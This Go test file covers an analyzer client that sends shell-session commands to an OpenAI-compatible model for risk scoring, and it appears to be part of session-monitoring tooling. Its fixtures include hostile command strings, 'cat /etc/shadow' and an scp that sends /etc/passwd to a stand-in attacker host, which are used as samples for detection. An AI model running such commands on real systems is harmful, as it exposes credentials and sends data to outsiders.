package analyzer

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestOpenAICompatibleClientAnalyze(t *testing.T) {
	var seenAuth string
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		seenAuth = r.Header.Get("Authorization")
		if r.URL.Path != "/chat/completions" {
			t.Fatalf("path = %q", r.URL.Path)
		}
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"read files\",\"risk_level\":\"high\",\"confidence\":\"high\",\"sensitive_data_observed\":\"possible\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL, APIKey: "secret"}
	result, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s1",
		Username:        "alice",
		Model:           "qwen/qwen3.6-flash",
		ReasoningEffort: "low",
		Commands:        []string{"cat /etc/shadow", "export API_KEY=already-redacted"},
		RuleFindings: []Finding{
			{
				RuleName:  "secret",
				Command:   "export TOKEN=already-redacted",
				RiskLevel: RiskHigh,
				Evidence:  "token=already-redacted",
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if result.RiskLevel != RiskHigh {
		t.Fatalf("RiskLevel = %q", result.RiskLevel)
	}
	if seenAuth != "Bearer secret" {
		t.Fatalf("Authorization = %q", seenAuth)
	}
	if seenBody.ReasoningEffort != "low" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	if seenBody.ResponseFormat.Type != "json_object" {
		t.Fatalf("ResponseFormat.Type = %q", seenBody.ResponseFormat.Type)
	}
	payload := decodeSeenPrompt(t, seenBody)
	if len(payload.Commands) != 2 {
		t.Fatalf("Commands = %#v", payload.Commands)
	}
	if len(payload.RuleFindings) != 1 {
		t.Fatalf("RuleFindings = %#v", payload.RuleFindings)
	}
	if payload.Commands[1] != "export API_KEY=already-redacted" {
		t.Fatalf("Commands[1] = %q", payload.Commands[1])
	}
	if payload.RuleFindings[0].Command != "export TOKEN=already-redacted" || payload.RuleFindings[0].Evidence != "token=already-redacted" {
		t.Fatalf("RuleFindings[0] = %#v", payload.RuleFindings[0])
	}
}

func TestOpenAICompatibleClientAnalyzeIncludesSessionSummaries(t *testing.T) {
	var seenBody seenChatRequest
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := json.NewDecoder(r.Body).Decode(&seenBody); err != nil {
			t.Fatalf("Decode() error = %v", err)
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"clustered activity\",\"risk_level\":\"medium\",\"confidence\":\"medium\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID:       "s2",
		Username:        "alice",
		Scope:           "requester_investigation",
		Model:           "openai/gpt-5.5-20260423",
		ReasoningEffort: "high",
		SessionSummaries: []Summary{
			{
				SessionID:   "s1",
				Username:    "alice",
				StartedAt:   "2026-06-28T17:00:00Z",
				RiskLevel:   RiskLow,
				SummaryJSON: `{"summary":"listed files"}`,
				FactsJSON:   `{"commands":["ls"]}`,
			},
		},
	})
	if err != nil {
		t.Fatalf("Analyze() error = %v", err)
	}
	if len(seenBody.Messages) != 2 {
		t.Fatalf("messages = %#v", seenBody.Messages)
	}
	if seenBody.ReasoningEffort != "high" {
		t.Fatalf("ReasoningEffort = %q", seenBody.ReasoningEffort)
	}
	payload := decodeSeenPrompt(t, seenBody)
	if payload.Scope != ScopeRequesterInvestigation {
		t.Fatalf("Scope = %q", payload.Scope)
	}
	if len(payload.SessionSummaries) != 1 {
		t.Fatalf("SessionSummaries = %#v", payload.SessionSummaries)
	}
	summary := payload.SessionSummaries[0]
	if summary.SessionID != "s1" || !strings.Contains(summary.SummaryJSON, "listed files") || !strings.Contains(summary.FactsJSON, `"ls"`) {
		t.Fatalf("SessionSummaries[0] = %#v", summary)
	}
}

func TestOpenAICompatibleClientAnalyzeRejectsInvalidRisk(t *testing.T) {
	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"summary\":\"bad\",\"risk_level\":\"spicy\",\"confidence\":\"high\",\"sensitive_data_observed\":\"none\",\"findings\":[]}"}}]}`))
	}))
	defer server.Close()

	client := OpenAICompatibleClient{BaseURL: server.URL}
	_, err := client.Analyze(context.Background(), AnalysisRequest{
		SessionID: "s1",
		Username:  "alice",
		Model:     "qwen/qwen3.6-flash",
	})
	if err == nil {
		t.Fatal("Analyze() error = nil")
	}
	if !strings.Contains(err.Error(), "risk_level") {
		t.Fatalf("Analyze() error = %v", err)
	}
}

func TestOpenAICompatibleClientAnalyzeNormalizesSensitiveDataObserved(t *testing.T) {
	tests := []struct {
		name    string
		content string
		want    string
	}{
		{
			name:    "boolean false",
			content: `{"summary":"ok","risk_level":"low","confidence":"high","sensitive_data_observed":false,"findings":[]}`,
			want:    "none",
		},
		{
			name:    "array of strings",
			content: `{"summary":"keys read","risk_level":"high","confidence":"high","sensitive_data_observed":["~/.ssh/id_rsa","/etc/passwd"],"findings":[]}`,
			want:    "~/.ssh/id_rsa, /etc/passwd",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result, err := decodeAnalysisResult(tt.content)
			if err != nil {
				t.Fatalf("decodeAnalysisResult() error = %v", err)
			}
			if result.SensitiveDataObserved != tt.want {
				t.Fatalf("SensitiveDataObserved = %q, want %q", result.SensitiveDataObserved, tt.want)
			}
		})
	}
}

func TestOpenAICompatibleClientAnalyzeNormalizesFindingStringLists(t *testing.T) {
	result, err := decodeAnalysisResult(`{
		"summary":"exfiltration",
		"risk_level":"high",
		"confidence":"high",
		"sensitive_data_observed":"possible",
		"findings":[{
			"rule_name":"data_exfiltration",
			"command":"scp /etc/passwd attacker@example.invalid:/tmp/passwd",
			"risk_level":"high",
			"categories":"exfiltration",
			"attack_techniques":"T1041",
			"evidence":"External transfer"
		}]
	}`)
	if err != nil {
		t.Fatalf("decodeAnalysisResult() error = %v", err)
	}
	if len(result.Findings) != 1 {
		t.Fatalf("Findings = %#v", result.Findings)
	}
	finding := result.Findings[0]
	if len(finding.Categories) != 1 || finding.Categories[0] != "exfiltration" {
		t.Fatalf("Categories = %#v", finding.Categories)
	}
	if len(finding.AttackTechniques) != 1 || finding.AttackTechniques[0] != "T1041" {
		t.Fatalf("AttackTechniques = %#v", finding.AttackTechniques)
	}
}

type seenChatRequest struct {
	ResponseFormat struct {
		Type string `json:"type"`
	} `json:"response_format"`
	Model           string `json:"model"`
	ReasoningEffort string `json:"reasoning_effort"`
	Messages        []struct {
		Role    string `json:"role"`
		Content string `json:"content"`
	} `json:"messages"`
}

type seenPromptPayload struct {
	SessionID            string    `json:"session_id"`
	Username             string    `json:"username"`
	PublicKeyFingerprint string    `json:"public_key_fingerprint,omitempty"`
	Scope                string    `json:"scope,omitempty"`
	Instructions         string    `json:"instructions"`
	Commands             []string  `json:"commands"`
	RuleFindings         []Finding `json:"rule_findings"`
	SessionSummaries     []Summary `json:"session_summaries,omitempty"`
}

func decodeSeenPrompt(t *testing.T, request seenChatRequest) seenPromptPayload {
	t.Helper()
	if len(request.Messages) != 2 {
		t.Fatalf("messages = %#v", request.Messages)
	}
	var payload seenPromptPayload
	if err := json.Unmarshal([]byte(request.Messages[1].Content), &payload); err != nil {
		t.Fatalf("user prompt payload is not JSON: %v", err)
	}
	return payload
}
